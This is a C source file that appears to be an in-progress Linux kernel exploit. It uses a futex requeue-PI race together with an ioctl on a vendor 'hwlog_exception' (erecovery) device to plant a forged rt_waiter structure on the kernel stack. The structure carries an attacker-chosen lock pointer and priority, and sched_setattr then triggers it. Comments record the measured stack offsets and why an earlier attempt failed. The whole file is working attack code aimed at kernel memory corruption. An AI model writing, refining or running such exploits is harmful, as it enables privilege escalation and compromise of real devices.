/* erecovery carrier, clean version.
 *
 * Round 19 failed because T issued MORE syscalls (a second ioctl, then printf)
 * right after the carrier.  Each of those pushes a fresh frame at the same
 * depth and overwrites the 1288 bytes we just planted -- including the dead
 * rt_waiter at stack+0x3bf0.
 *
 * Here T does exactly one syscall (the carrier) and then spins in pure
 * userspace, so the copied bytes survive until main triggers sched_setattr(T).
 *
 * Geometry (measured, see notes/ERECOVERY-CARRIER.md):
 *   SyS_ioctl 0x40 + do_vfs_ioctl 0x90 + erecovery_ioctl 0x10 = 0xe0
 *   erecovery_write_event_user frame 0x540, buffer sp+0x30, len 1288
 *   buffer depth = 0xe0 + 0x540 - 0x30 = 0x5f0  -> spans [0xe8, 0x5f0]
 *   waiter at 0x2d0  ->  offset inside buffer = 0x380
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_carrier_done;
static volatile long g_ioctl_ret = -999;
static volatile int g_ioctl_errno;
static volatile int g_did_ioctl;
static volatile long g_futex_ret = -999;
static volatile int g_futex_errno, g_futex_done;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val, g_prio_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    errno = 0;
    long fr = futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_futex_ret = fr; g_futex_errno = errno; g_futex_done = 1;

    while (!g_go)
        __asm__ __volatile__("yield" ::: "memory");

    /* ONE syscall.  No printf, no second ioctl -- anything else would push a
     * new frame at the same depth and wipe the bytes we are planting. */
    errno = 0;
    g_ioctl_ret = ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_ioctl_errno = errno;
    g_did_ioctl = 1;

    /* pure userspace from here */
    for (;;)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_lock_val = (argc > 1) ? strtoull(argv[1], NULL, 0) : 0;
    g_prio_val = (argc > 2) ? strtoull(argv[2], NULL, 0) : 139;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f)) if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[ec] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    printf("[ec] fd=%d minor=%d lock=%#llx prio=%llu\n", g_fd, minor,
           (unsigned long long)g_lock_val, (unsigned long long)g_prio_val);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x00/8] = 0;                  /* tree_entry.__rb_parent_color */
    w[0x08/8] = 0;                  /* rb_right */
    w[0x10/8] = 0;                  /* rb_left */
    w[0x18/8] = 0;                  /* pi_tree_entry.pc */
    w[0x30/8] = 0;                  /* task */
    w[0x38/8] = g_lock_val;         /* lock  <- the interesting field */
    *(uint32_t *)((char *)w + 0x40) = (uint32_t)g_prio_val;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[ec] requeue=%ld errno=%d\n", r, errno);

    g_go = 1;
    /* Wait until T has really issued the carrier (no blind sleep). */
    for (int i = 0; i < 600 && !g_did_ioctl; i++)
        usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[ec] T futex_ret=%ld futex_errno=%d futex_done=%d\n", g_futex_ret, g_futex_errno, g_futex_done);
    printf("[ec] T did_ioctl=%d ret=%ld errno=%d\n", g_did_ioctl, g_ioctl_ret, g_ioctl_errno);
    printf("[ec] sched_setattr(T) -> %ld errno=%d\n", sr, errno);
    printf("[ec] RETURNED\n");
    fflush(stdout);
    (void)g_carrier_done;
    return 0;
}
